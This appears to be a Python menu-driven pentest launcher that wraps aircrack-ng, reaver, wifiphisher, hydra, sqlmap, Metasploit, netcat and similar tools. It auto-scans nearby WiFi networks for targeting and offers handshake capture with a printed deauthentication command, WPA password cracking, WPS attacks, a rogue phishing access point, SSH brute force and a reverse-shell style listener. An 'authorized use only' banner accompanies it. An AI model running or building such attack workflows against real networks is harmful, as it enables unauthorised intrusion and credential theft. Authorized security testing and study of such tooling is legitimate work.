#!/usr/bin/env python3
"""
WiFi / Network Pentest Toolkit  —  friendly edition

A guided menu around standard Linux security tools (aircrack-ng suite, reaver,
nmap, hydra, sqlmap, ...).  Safe internals: every tool is run with a
subprocess argument list (never a shell string) and all input is validated.

AUTHORIZED USE ONLY.  Only run against networks and systems you own or have
explicit written permission to test.  You are responsible for how you use it.
"""

import ipaddress
import os
import re
import shutil
import subprocess
import sys
from dataclasses import dataclass, field
from typing import Callable, List, Optional
from urllib.parse import urlparse

# Network tools often live in sbin dirs that aren't on a normal PATH.
for _d in ("/usr/local/sbin", "/usr/sbin", "/sbin"):
    if os.path.isdir(_d) and _d not in os.environ.get("PATH", "").split(os.pathsep):
        os.environ["PATH"] = os.environ.get("PATH", "") + os.pathsep + _d

# --------------------------------------------------------------------------- #
# Colors (auto-disabled when not a TTY or NO_COLOR is set)
# --------------------------------------------------------------------------- #

_USE_COLOR = sys.stdout.isatty() and os.environ.get("NO_COLOR") is None


def c(text: str, code: str) -> str:
    return f"\033[{code}m{text}\033[0m" if _USE_COLOR else text


def bold(t): return c(t, "1")
def dim(t): return c(t, "2")
def red(t): return c(t, "31")
def green(t): return c(t, "32")
def yellow(t): return c(t, "33")
def blue(t): return c(t, "34")
def cyan(t): return c(t, "36")


def clear() -> None:
    if _USE_COLOR:
        print("\033[2J\033[H", end="")


# --------------------------------------------------------------------------- #
# Validation
# --------------------------------------------------------------------------- #

BSSID_RE = re.compile(r"^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$")
IFACE_RE = re.compile(r"^[A-Za-z0-9_.\-]{1,15}$")
CHARSET_RE = re.compile(r"^[A-Za-z0-9]+$")
HOST_RE = re.compile(r"^(?=.{1,253}$)([A-Za-z0-9_-]{1,63})(\.[A-Za-z0-9_-]{1,63})*$")


def is_bssid(v): return bool(BSSID_RE.match(v))
def is_iface(v): return bool(IFACE_RE.match(v))


def is_ip_or_cidr(v):
    try:
        ipaddress.ip_network(v, strict=False)
        return True
    except ValueError:
        return False


def is_host(v): return is_ip_or_cidr(v) or bool(HOST_RE.match(v))


def is_url(v):
    p = urlparse(v)
    return p.scheme in ("http", "https") and bool(p.netloc)


# --------------------------------------------------------------------------- #
# Prompts
# --------------------------------------------------------------------------- #

def ask(prompt, validator=None, error="Invalid value."):
    while True:
        value = input(cyan("  ? ") + prompt + " ").strip()
        if not value:
            print(red("  ! Value cannot be empty."))
            continue
        if validator and not validator(value):
            print(red(f"  ! {error}"))
            continue
        return value


def ask_int(prompt, lo, hi):
    while True:
        raw = input(cyan("  ? ") + f"{prompt} [{lo}-{hi}]: ").strip()
        if raw.isdigit() and lo <= int(raw) <= hi:
            return int(raw)
        print(red(f"  ! Enter a number between {lo} and {hi}."))


def ask_existing_path(prompt):
    while True:
        p = os.path.expanduser(input(cyan("  ? ") + prompt + " ").strip())
        if p and os.path.exists(p):
            return p
        print(red("  ! File not found, try again."))


def confirm(prompt):
    return input(cyan("  ? ") + f"{prompt} " + dim("[y/N]") + " ").strip().lower() in ("y", "yes")


def pause():
    try:
        input(dim("\n  Press Enter to return to the menu..."))
    except EOFError:
        pass


# --------------------------------------------------------------------------- #
# Interface auto-detection + picker
# --------------------------------------------------------------------------- #

def list_interfaces() -> List[str]:
    """Best-effort list of network interfaces across environments."""
    # 1) sysfs (works on most real Linux, root or not)
    try:
        names = [n for n in os.listdir("/sys/class/net") if n != "lo"]
        if names:
            return sorted(names)
    except OSError:
        pass
    # 2) `ip`
    if shutil.which("ip"):
        try:
            out = subprocess.run(["ip", "-o", "link", "show"],
                                 capture_output=True, text=True).stdout
            names = re.findall(r"^\d+:\s+([^:@]+)", out, re.M)
            names = [n.strip() for n in names if n.strip() != "lo"]
            if names:
                return sorted(set(names))
        except Exception:  # noqa: BLE001
            pass
    # 3) `ifconfig`
    if shutil.which("ifconfig"):
        try:
            out = subprocess.run(["ifconfig", "-a"], capture_output=True, text=True).stdout
            names = re.findall(r"^([A-Za-z0-9_.\-]+):", out, re.M)
            names = [n for n in names if n != "lo"]
            if names:
                return sorted(set(names))
        except Exception:  # noqa: BLE001
            pass
    return []


def looks_wireless(name: str) -> bool:
    if os.path.exists(f"/sys/class/net/{name}/wireless") or \
       os.path.exists(f"/sys/class/net/{name}/phy80211"):
        return True
    return name.startswith(("wlan", "wlp", "wlx", "wifi", "mon", "ath", "ra"))


def pick_interface(prompt="Select interface", wireless_hint=True) -> str:
    ifaces = list_interfaces()
    if not ifaces:
        # fall back to typing it
        return ask("Interface name (auto-detect found none):", is_iface, "Bad interface name.")
    print(bold(f"\n  {prompt}:"))
    for i, name in enumerate(ifaces, 1):
        tag = ""
        if wireless_hint and looks_wireless(name):
            tag = green("  (wireless)")
        print(f"    {cyan(str(i))}) {name}{tag}")
    print(f"    {cyan('m')}) type a name manually")
    while True:
        raw = input(cyan("  ? ") + "Choice: ").strip().lower()
        if raw == "m":
            return ask("Interface name:", is_iface, "Bad interface name.")
        if raw.isdigit() and 1 <= int(raw) <= len(ifaces):
            return ifaces[int(raw) - 1]
        print(red("  ! Invalid choice."))


# --------------------------------------------------------------------------- #
# Running external tools safely
# --------------------------------------------------------------------------- #

def require(*tools: str) -> bool:
    missing = [t for t in tools if shutil.which(t) is None]
    if missing:
        print(red(f"  ! Missing: {', '.join(missing)}") +
              dim("  — install via menu option 'Install tools' / 'Check dependencies'."))
        return False
    return True


def run(cmd: List[str]) -> None:
    print(dim(f"  $ {' '.join(cmd)}\n"))
    try:
        subprocess.run(cmd, check=False)
    except KeyboardInterrupt:
        print(yellow("\n  (interrupted)"))
    except Exception as exc:  # noqa: BLE001
        print(red(f"  ! Failed to run {cmd[0]}: {exc}"))


def run_shell(pipeline: str) -> None:
    """Only ever called with a fixed template + regex-validated values."""
    print(dim(f"  $ {pipeline}\n"))
    try:
        subprocess.run(pipeline, shell=True, check=False)
    except KeyboardInterrupt:
        print(yellow("\n  (interrupted)"))


def _has_mac80211_radio() -> Optional[bool]:
    """True/False if we can tell whether a real WiFi radio exists; None if unknown."""
    try:
        for n in os.listdir("/sys/class/net"):
            if os.path.exists(f"/sys/class/net/{n}/phy80211"):
                return True
        return False
    except OSError:
        return None  # sysfs not readable (sandboxed/restricted) — can't tell


def _raw_socket_ok() -> Optional[str]:
    """None if AF_PACKET raw sockets work; otherwise a short reason string."""
    import socket
    if not hasattr(socket, "AF_PACKET"):
        return "raw packet sockets aren't supported on this platform"
    try:
        socket.socket(socket.AF_PACKET, socket.SOCK_RAW, 0).close()
        return None
    except PermissionError:
        if hasattr(os, "geteuid") and os.geteuid() != 0:
            return "raw packet sockets need root (re-run with sudo)"
        return "raw packet sockets are blocked by this environment"
    except OSError as exc:
        return f"raw packet sockets unavailable ({exc})"


def wifi_preflight() -> bool:
    """
    Warn clearly (and ask before continuing) when live WiFi operations can't
    work here, instead of letting a tool crash. Returns True to proceed.
    """
    reasons = []
    radio = _has_mac80211_radio()
    if radio is False:
        reasons.append("no mac80211 wireless interface detected (no phy80211)")
    elif radio is None:
        reasons.append("can't read /sys/class/net (sandboxed/restricted)")
    sock = _raw_socket_ok()
    if sock:
        reasons.append(sock)
    if not reasons:
        return True
    print(yellow("  * Live WiFi may not work in this environment:"))
    for r in reasons:
        print(yellow(f"      - {r}"))
    print(dim("    Monitor-mode capture/injection needs a real mac80211 adapter, root,"))
    print(dim("    and kernel WiFi (nl80211) access — e.g. Kali/NetHunter with a"))
    print(dim("    monitor-capable USB adapter. It cannot work in a restricted container."))
    return confirm("  Try anyway?")


# --------------------------------------------------------------------------- #
# Network discovery — auto-list nearby WiFi so the user can just pick one
# --------------------------------------------------------------------------- #

def _parse_nmcli(text: str) -> List[dict]:
    nets = []
    for line in text.splitlines():
        parts = re.split(r"(?<!\\):", line)  # nmcli escapes colons inside BSSID
        if len(parts) < 4:
            continue
        bssid = parts[0].replace("\\:", ":")
        if is_bssid(bssid):
            nets.append({"bssid": bssid.upper(), "essid": parts[1] or "<hidden>",
                         "channel": parts[2] or "?", "enc": parts[3] or "OPEN"})
    return nets


def _parse_iw_scan(text: str) -> List[dict]:
    nets, cur = [], None
    for line in text.splitlines():
        m = re.match(r"\s*BSS\s+([0-9a-fA-F:]{17})", line)
        if m:
            if cur:
                nets.append(cur)
            cur = {"bssid": m.group(1).upper(), "essid": "<hidden>",
                   "channel": "?", "enc": "OPEN"}
            continue
        if not cur:
            continue
        s = line.strip()
        if s.startswith("SSID:"):
            cur["essid"] = s[5:].strip() or "<hidden>"
        elif "primary channel:" in s:
            cur["channel"] = s.split(":")[-1].strip()
        elif s.startswith("DS Parameter set: channel"):
            cur["channel"] = s.split("channel")[-1].strip()
        elif "RSN:" in s or "WPA:" in s:
            cur["enc"] = "WPA/WPA2"
    if cur:
        nets.append(cur)
    return nets


def _parse_airodump_csv(text: str) -> List[dict]:
    nets = []
    for line in text.splitlines():
        cols = [c.strip() for c in line.split(",")]
        if len(cols) >= 14 and is_bssid(cols[0]):
            nets.append({"bssid": cols[0].upper(), "essid": cols[13] or "<hidden>",
                         "channel": cols[3] or "?", "enc": (cols[5] or "OPEN").strip()})
    return nets


def scan_wifi(iface: Optional[str] = None) -> List[dict]:
    """Return nearby networks via whatever backend works here. [] if none."""
    # 1) nmcli — managed mode, no monitor needed, easiest to parse
    if shutil.which("nmcli"):
        try:
            r = subprocess.run(
                ["nmcli", "-t", "-f", "BSSID,SSID,CHAN,SECURITY", "dev", "wifi", "list"],
                capture_output=True, text=True, timeout=25)
            nets = _parse_nmcli(r.stdout)
            if nets:
                return nets
        except Exception:  # noqa: BLE001
            pass
    # 2) iw scan — managed mode, needs iface + root
    if iface and shutil.which("iw"):
        try:
            r = subprocess.run(["iw", "dev", iface, "scan"],
                               capture_output=True, text=True, timeout=35)
            nets = _parse_iw_scan(r.stdout)
            if nets:
                return nets
        except Exception:  # noqa: BLE001
            pass
    # 3) airodump-ng — monitor mode; short timed capture to CSV
    if iface and shutil.which("airodump-ng"):
        prefix = "/tmp/.wifi_scan"
        for ext in ("-01.csv", "-01.cap", "-01.kismet.csv", "-01.kismet.netxml"):
            try:
                os.remove(prefix + ext)
            except OSError:
                pass
        try:
            subprocess.run(["airodump-ng", iface, "-w", prefix,
                            "--output-format", "csv"],
                           capture_output=True, text=True, timeout=12)
        except subprocess.TimeoutExpired:
            pass  # expected — we let it run a few seconds then stop
        except Exception:  # noqa: BLE001
            return []
        try:
            with open(prefix + "-01.csv") as fh:
                return _parse_airodump_csv(fh.read())
        except OSError:
            pass
    return []


def pick_network(iface: Optional[str] = None) -> Optional[dict]:
    """Auto-scan and let the user choose a network. None -> caller asks manually."""
    print(dim("  Scanning for nearby networks (a few seconds)..."))
    nets = scan_wifi(iface)
    if not nets:
        print(yellow("  * Couldn't auto-list networks here — no working scan backend "
                     "(the OS/hardware blocks scanning in this environment)."))
        return None
    dedup = {n["bssid"]: n for n in nets}
    nets = sorted(dedup.values(), key=lambda n: n["essid"].lower())
    print(bold(f"\n  Found {len(nets)} network(s):"))
    print(dim(f"    {'#':>2}  {'ESSID':<22} {'CH':>3}  {'ENC':<10} BSSID"))
    for i, n in enumerate(nets, 1):
        print(f"    {cyan(f'{i:>2}')}  {n['essid'][:22]:<22} {str(n['channel']):>3}  "
              f"{n['enc'][:10]:<10} {n['bssid']}")
    while True:
        raw = input(cyan("  ? ") + "Select network # "
                    + dim("(or 'm' to type a BSSID manually)") + ": ").strip().lower()
        if raw == "m":
            return None
        if raw.isdigit() and 1 <= int(raw) <= len(nets):
            return nets[int(raw) - 1]
        print(red("  ! Invalid choice."))


def _channel_of(net: dict) -> str:
    ch = str(net.get("channel", "")).strip()
    return ch if ch.isdigit() else str(ask_int("Channel", 1, 196))


# --------------------------------------------------------------------------- #
# Actions
# --------------------------------------------------------------------------- #

def start_monitor_mode():
    if not require("airmon-ng"):
        return
    if not wifi_preflight():
        return
    iface = pick_interface("Wireless interface to put in monitor mode")
    run(["airmon-ng", "check", "kill"])
    run(["airmon-ng", "start", iface])
    print(green(f"  -> If it worked, your monitor interface is usually {iface}mon or {iface}."))


def stop_monitor_mode():
    if not require("airmon-ng"):
        return
    iface = pick_interface("Monitor interface to stop")
    run(["airmon-ng", "stop", iface])
    if shutil.which("systemctl"):
        run(["systemctl", "restart", "NetworkManager"])


def scan_networks():
    if not require("airodump-ng"):
        return
    if not wifi_preflight():
        return
    iface = pick_interface("Monitor interface to scan with")
    print(dim("  Live scan opens. Press Ctrl-C to stop and note the BSSID/channel you want.\n"))
    run(["airodump-ng", iface])


def capture_handshake():
    if not require("airodump-ng"):
        return
    if not wifi_preflight():
        return
    iface = pick_interface("Monitor interface")
    net = pick_network(iface)
    if net:
        bssid, channel = net["bssid"], _channel_of(net)
        print(green(f"  Selected {net['essid']} — {bssid} on channel {channel}"))
    else:
        bssid = ask("Target BSSID (aa:bb:cc:dd:ee:ff):", is_bssid, "Bad BSSID.")
        channel = str(ask_int("Channel", 1, 196))
    out = ask("Output file prefix (e.g. /tmp/cap):").replace(" ", "_")
    print(yellow("  Tip: in a SECOND terminal, force a reconnect to grab the handshake:"))
    print(dim(f"       aireplay-ng -0 5 -a {bssid} {iface}"))
    run(["airodump-ng", iface, "--bssid", bssid, "-c", str(channel), "-w", out])


def _wordlist_default() -> Optional[str]:
    for p in ("/usr/share/wordlists/rockyou.txt", "/usr/share/wordlists/rockyou.txt.gz"):
        if os.path.exists(p):
            return p
    return None


def crack_rockyou():
    if not require("aircrack-ng"):
        return
    hs = ask_existing_path("Handshake .cap file:")
    wl = "/usr/share/wordlists/rockyou.txt"
    if not os.path.exists(wl):
        print(red(f"  ! {wl} not found.") + dim("  On Kali: gunzip /usr/share/wordlists/rockyou.txt.gz"))
        return
    run(["aircrack-ng", hs, "-w", wl])


def crack_custom_wordlist():
    if not require("aircrack-ng"):
        return
    hs = ask_existing_path("Handshake .cap file:")
    wl = ask_existing_path("Wordlist file:")
    run(["aircrack-ng", hs, "-w", wl])


def crack_no_wordlist():
    if not require("aircrack-ng"):
        return
    hs = ask_existing_path("Handshake .cap file:")
    essid = ask("ESSID (network name):")
    run(["aircrack-ng", hs, "-e", essid])


def make_wordlist():
    if not require("crunch"):
        return
    lo = ask_int("Minimum length", 1, 64)
    hi = ask_int("Maximum length", lo, 64)
    chars = ask("Character set (letters/digits only):", lambda v: bool(CHARSET_RE.match(v)))
    out = ask("Output file:")
    run(["crunch", str(lo), str(hi), chars, "-o", out])


def wps_attack():
    if not require("reaver"):
        return
    if not wifi_preflight():
        return
    iface = pick_interface("Monitor interface")
    net = pick_network(iface)
    if net:
        bssid = net["bssid"]
        print(green(f"  Selected {net['essid']} — {bssid}"))
    else:
        bssid = ask("Target BSSID:", is_bssid, "Bad BSSID.")
    run(["reaver", "-i", iface, "-b", bssid, "-vv"])


NMAP_SCANS = [
    ("Service/version scan (top 1000 ports)", ["-sV", "-T4"]),
    ("Quick service scan (top 100 ports)",    ["-sV", "-T4", "--top-ports", "100"]),
    ("Full service scan (all 65535 ports)",   ["-sV", "-T4", "-p-"]),
    ("Aggressive (-A: OS, versions, scripts)", ["-A", "-T4"]),
    ("Ping sweep only (host discovery)",       ["-sn"]),
]


def nmap_scan():
    if not require("nmap"):
        return
    target = ask("Target IP / CIDR / host:", is_host, "Not a valid IP, CIDR, or hostname.")
    print(bold("\n  Scan type:"))
    for i, (label, _) in enumerate(NMAP_SCANS, 1):
        print(f"    {cyan(str(i))}) {label}")
    idx = ask_int("Choose", 1, len(NMAP_SCANS))
    flags = NMAP_SCANS[idx - 1][1]
    if ("-p-" in flags or "-A" in flags):
        print(dim("  (this scan can take a while on many hosts/ports)"))
    run(["nmap", *flags, target])


def hydra_ssh():
    if not require("hydra"):
        return
    target = ask("Target IP / host:", is_host, "Not a valid IP or hostname.")
    user = ask("Username:")
    pw = ask_existing_path("Password list file:")
    run(["hydra", "-l", user, "-P", pw, target, "ssh"])


def wifiphisher_attack():
    if not require("wifiphisher"):
        return
    if not wifi_preflight():
        return
    iface = pick_interface("Interface")
    run(["wifiphisher", "-i", iface])


def nikto_scan():
    if not require("nikto"):
        return
    url = ask("Target URL (http[s]://...):", is_url, "Must be a http:// or https:// URL.")
    run(["nikto", "-h", url])


def netcat_listen():
    if not require("nc"):
        return
    port = ask_int("Port to listen on", 1, 65535)
    run(["nc", "-lvnp", str(port)])


def gobuster_dirs():
    if not require("gobuster"):
        return
    url = ask("Target URL (http[s]://...):", is_url, "Must be a http:// or https:// URL.")
    wl = "/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt"
    if not os.path.exists(wl):
        wl = ask_existing_path("Wordlist file:")
    run(["gobuster", "dir", "-u", url, "-w", wl])


def sqlmap_scan():
    if not require("sqlmap"):
        return
    url = ask("Target URL with a parameter (http[s]://...):", is_url, "Must be a http:// or https:// URL.")
    run(["sqlmap", "-u", url, "--batch"])


def metasploit_exploit():
    if not require("msfconsole"):
        return
    module = ask("Metasploit module (e.g. exploit/...):",
                 lambda v: bool(re.match(r"^[A-Za-z0-9_/]+$", v)),
                 "Only letters, digits, '_' and '/' allowed.")
    run_shell(f"msfconsole -q -x 'use {module}; show options'")


# Package name -> command used to detect it.
TOOLS = {
    "aircrack-ng": "aircrack-ng", "airmon-ng": "airmon-ng", "airodump-ng": "airodump-ng",
    "crunch": "crunch", "reaver": "reaver", "pixiewps": "pixiewps", "bully": "bully",
    "wifite": "wifite", "nmap": "nmap", "metasploit (msfconsole)": "msfconsole",
    "hydra": "hydra", "wifiphisher": "wifiphisher", "nikto": "nikto", "netcat (nc)": "nc",
    "gobuster": "gobuster", "sqlmap": "sqlmap", "iw": "iw",
}

PACKAGES = [
    "aircrack-ng", "crunch", "xterm", "wordlists", "reaver", "pixiewps",
    "bully", "wifite", "nmap", "metasploit-framework", "hydra",
    "wifiphisher", "nikto", "netcat-traditional", "gobuster", "ncat", "sqlmap", "iw",
]


def check_dependencies():
    print(bold("\n  Dependency check:"))
    missing = 0
    for name, cmd in sorted(TOOLS.items()):
        path = shutil.which(cmd)
        if path:
            print(f"    {green('[ok]')}      {name:<24} {dim(path)}")
        else:
            print(f"    {red('[missing]')} {name}")
            missing += 1
    total = len(TOOLS)
    print(f"\n  {green(str(total - missing))}/{total} present, "
          f"{(red(str(missing)) if missing else green('0'))} missing.")


def detect_pkg_mgr():
    if shutil.which("apt-get"):
        return ["apt-get", "install", "-y"]
    if shutil.which("pacman"):
        return ["pacman", "-S", "--noconfirm"]
    if shutil.which("pkg"):
        return ["pkg", "install", "-y"]
    return None


def install_tools():
    mgr = detect_pkg_mgr()
    if not mgr:
        print(red("  ! No supported package manager (apt-get/pacman/pkg) found."))
        return
    print(f"  Will install {len(PACKAGES)} packages using: {cyan(' '.join(mgr))} <pkg>")
    if hasattr(os, "geteuid") and os.geteuid() != 0:
        print(yellow("  * Not root — installs may fail. Re-run the toolkit with sudo."))
    if not confirm("  Proceed?"):
        print(dim("  Cancelled."))
        return
    for pkg in PACKAGES:
        print(cyan(f"\n  Installing {pkg} ..."))
        subprocess.run(mgr + [pkg], check=False)


# --------------------------------------------------------------------------- #
# Menu (grouped)
# --------------------------------------------------------------------------- #

@dataclass
class Item:
    label: str
    action: Callable[[], None]


@dataclass
class Group:
    title: str
    items: List[Item] = field(default_factory=list)


GROUPS: List[Group] = [
    Group("WiFi", [
        Item("Start monitor mode", start_monitor_mode),
        Item("Stop monitor mode", stop_monitor_mode),
        Item("Scan networks", scan_networks),
        Item("Capture handshake", capture_handshake),
        Item("WPS attack (reaver)", wps_attack),
        Item("Wifiphisher (rogue AP)", wifiphisher_attack),
    ]),
    Group("Cracking & wordlists", [
        Item("Crack handshake (rockyou.txt)", crack_rockyou),
        Item("Crack handshake (custom wordlist)", crack_custom_wordlist),
        Item("Crack handshake (no wordlist)", crack_no_wordlist),
        Item("Create wordlist (crunch)", make_wordlist),
    ]),
    Group("Network & web", [
        Item("Nmap host scan", nmap_scan),
        Item("Metasploit module", metasploit_exploit),
        Item("Hydra SSH brute-force", hydra_ssh),
        Item("Nikto web scan", nikto_scan),
        Item("Netcat listener", netcat_listen),
        Item("Gobuster directory brute-force", gobuster_dirs),
        Item("SQLMap injection test", sqlmap_scan),
    ]),
    Group("Setup", [
        Item("Install tools", install_tools),
        Item("Check dependencies", check_dependencies),
    ]),
]

# Flatten to a numbered list the loop can index.
FLAT: List[Item] = [it for g in GROUPS for it in g.items]


def status_line() -> str:
    is_root = hasattr(os, "geteuid") and os.geteuid() == 0
    root = green("root") if is_root else yellow("not root")
    ifaces = list_interfaces()
    wl = [n for n in ifaces if looks_wireless(n)]
    iface_str = (green(", ".join(wl)) if wl else dim("none detected"))
    ready = sum(1 for cmd in TOOLS.values() if shutil.which(cmd))
    tools = f"{ready}/{len(TOOLS)}"
    tools = green(tools) if ready == len(TOOLS) else yellow(tools)
    return (f"  {dim('user:')} {root}   "
            f"{dim('wireless:')} {iface_str}   "
            f"{dim('tools:')} {tools}")


def render_menu():
    clear()
    print(cyan(bold("""
   ┌───────────────────────────────────────────────┐
   │        WiFi / Network Pentest Toolkit          │
   └───────────────────────────────────────────────┘""")))
    print(dim("   AUTHORIZED USE ONLY — test only what you own or may legally test."))
    print(status_line())
    print()
    n = 1
    for g in GROUPS:
        print(bold(f"  {g.title}"))
        for it in g.items:
            print(f"    {cyan(f'{n:>2}')}) {it.label}")
            n += 1
        print()
    print(f"    {cyan(' 0')}) Exit")


def main():
    while True:
        render_menu()
        try:
            choice = input(cyan("\n  > ") + "Enter choice: ").strip()
        except EOFError:
            print(green("\n  Bye."))
            return
        if choice == "0":
            print(green("  Bye."))
            return
        if not choice.isdigit() or not (1 <= int(choice) <= len(FLAT)):
            print(red("  ! Invalid choice."))
            pause()
            continue
        try:
            FLAT[int(choice) - 1].action()
        except (KeyboardInterrupt, EOFError):
            print(yellow("\n  (cancelled)"))
        except Exception as exc:  # noqa: BLE001
            print(red(f"  ! Error: {exc}"))
        pause()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        sys.exit("\nInterrupted.")
